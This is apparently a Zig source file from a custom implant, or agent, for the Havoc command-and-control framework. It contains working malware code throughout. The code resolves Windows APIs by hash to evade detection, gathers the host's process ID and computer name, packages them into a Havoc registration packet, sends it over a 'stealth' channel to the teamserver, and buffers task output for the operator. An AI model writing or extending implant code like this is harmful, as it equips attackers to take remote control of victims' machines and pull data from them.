const std = @import("std");
const root = @import("../root.zig");
const common = root.common;
const defs = root.definitions;
const resolver = root.api.resolver;
const client = @import("client.zig");
const dbg = common.dbg;

pub var registered_agent_id_str: [4]u8 = undefined;

// Dynamic buffer for task output (Unmanaged pattern in Zig 0.16.0)
// CRITICAL: This buffer MUST use a stable allocator (page_allocator) 
// because it persists across multiple loop iterations.
pub var task_output_buffer: std.ArrayList(u8) = std.ArrayList(u8).empty;
var task_output_initialized: bool = false;

pub fn init_havoc(allocator: std.mem.Allocator) void {
    _ = allocator;
    if (!task_output_initialized) {
        task_output_buffer = std.ArrayList(u8).empty;
        task_output_initialized = true;
    }
}

pub fn get_random_string(out: *[4]u8) void {
    const system_time_ptr = @as(*const [2]u32, @ptrFromInt(0x7FFE0008));
    const seed = @as(u64, system_time_ptr[0]) ^ (@as(u64, system_time_ptr[1]) << 32);
    var prng = std.Random.DefaultPrng.init(seed);
    const random = prng.random();

    const charset = "abcdefghijklmnopqrstuvwxyz";
    for (out, 0..) |_, i| {
        out[i] = charset[random.uintLessThan(usize, charset.len)];
    }
}

pub fn registerAgent(allocator: std.mem.Allocator) !bool {
    init_havoc(allocator);
    dbg("Registering Agent with Havoc Teamserver...", .{});
    dbg("Agent ID: {s}", .{registered_agent_id_str});

    // 1. Resolve APIs
    const getpid: defs.KERNEL32.GET_CURRENT_PROCESS_ID = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETCURRENTPROCESSID) orelse return error.ApiResolutionFailed);
    const gethostname: defs.KERNEL32.GET_COMPUTER_NAME_W = @ptrCast(resolver.resolveAPI(defs.HASHES.H_KERNEL32, defs.HASHES.H_GETCOMPUTERNAMEW) orelse return error.ApiResolutionFailed);

    // 2. Get Metadata
    var pid_str_buf: [16]u8 = undefined;
    const pid_str = try std.fmt.bufPrint(&pid_str_buf, "{d}", .{getpid()});

    var hostname_w: [64:0]u16 = undefined;
    var hostname_size: u32 = hostname_w.len;
    var hostname_utf8: [64]u8 = undefined;
    var hostname_len: usize = 0;

    if (gethostname(&hostname_w, &hostname_size) != 0) {
        var i: usize = 0;
        while (i < hostname_size and i < hostname_utf8.len) : (i += 1) {
            const c = hostname_w[i];
            if (c == 0) break;
            hostname_utf8[i] = if (c < 128) @as(u8, @truncate(c)) else '?';
        }
        hostname_len = i;
    }
    const hostname = if (hostname_len > 0) hostname_utf8[0..hostname_len] else "ZIG-STATION";

    dbg("Hostname: {s}", .{hostname});

    const RegisterData = struct {
        AgentID: []const u8,
        Hostname: []const u8,
        Username: []const u8,
        Domain: []const u8 = "",
        InternalIP: []const u8,
        @"Process Path": []const u8 = "C:\\Windows\\System32\\cmd.exe",
        @"Process ID": []const u8,
        @"Process Parent ID": []const u8 = "0",
        @"Process Arch": []const u8 = "x64",
        @"Process Elevated": u32 = 0,
        @"OS Build": []const u8 = "NOT IMPLEMENTED YET",
        Sleep: u32 = 1,
        @"Process Name": []const u8 = "cmd.exe",
        @"OS Version": []const u8 = "10.0.1.0.19045",
    };

    const reg_data = RegisterData{
        .AgentID = registered_agent_id_str[0..],
        .Hostname = hostname,
        .Username = "ADMIN",
        .InternalIP = "192.168.1.50",
        .@"Process ID" = pid_str,
    };

    // Use transient allocator for local JSON buffers
    var data_buf: [2048]u8 = undefined;
    var data_w = std.Io.Writer.fixed(&data_buf);
    try std.json.Stringify.value(reg_data, .{}, &data_w);
    const data_json = data_w.buffered();

    const encoder = std.base64.standard.Encoder;
    const b64_len = encoder.calcSize(data_json.len);
    const b64_buf = try allocator.alloc(u8, b64_len);
    defer allocator.free(b64_buf);
    const b64_data = encoder.encode(b64_buf, data_json);

    const HavocRequest = struct {
        task: []const u8,
        data: []const u8,
    };

    var req_buf: [4096]u8 = undefined;
    var req_w = std.Io.Writer.fixed(&req_buf);
    try std.json.Stringify.value(HavocRequest{ .task = "register", .data = b64_data }, .{}, &req_w);
    const req_json = req_w.buffered();

    var final_packet = std.ArrayList(u8).empty;
    defer final_packet.deinit(allocator);

    const total_size: u32 = @as(u32, @intCast(req_json.len + 12));
    var size_bytes: [4]u8 = undefined;
    std.mem.writeInt(u32, &size_bytes, total_size, .big);

    try final_packet.appendSlice(allocator, &size_bytes);
    try final_packet.appendSlice(allocator, "AAAA");
    try final_packet.appendSlice(allocator, &registered_agent_id_str);
    try final_packet.appendSlice(allocator, req_json);

    const response = client.sendStealthRequest(allocator, final_packet.items) catch |err| {
        dbg("Havoc Registration request failed: {any}", .{err});
        return false;
    };
    
    defer allocator.free(response);
    dbg("Havoc Registration attempt. Server returned: {s}", .{response});
    const success = std.mem.indexOf(u8, response, "registered") != null;
    return success;
}

pub fn reportTaskOutput(allocator: std.mem.Allocator, task_id: u32, output: []const u8) !void {
    _ = allocator;
    if (!task_output_initialized) return error.NotInitialized;
    
    // Header format: [ID (4 bytes)][Len (4 bytes)]
    var header: [8]u8 = undefined;
    std.mem.writeInt(u32, header[0..4], task_id, .little);
    std.mem.writeInt(u32, header[4..8], @as(u32, @intCast(output.len)), .little);

    // CRITICAL: Always use page_allocator for the global persistent buffer
    try task_output_buffer.appendSlice(std.heap.page_allocator, &header);
    try task_output_buffer.appendSlice(std.heap.page_allocator, output);
}
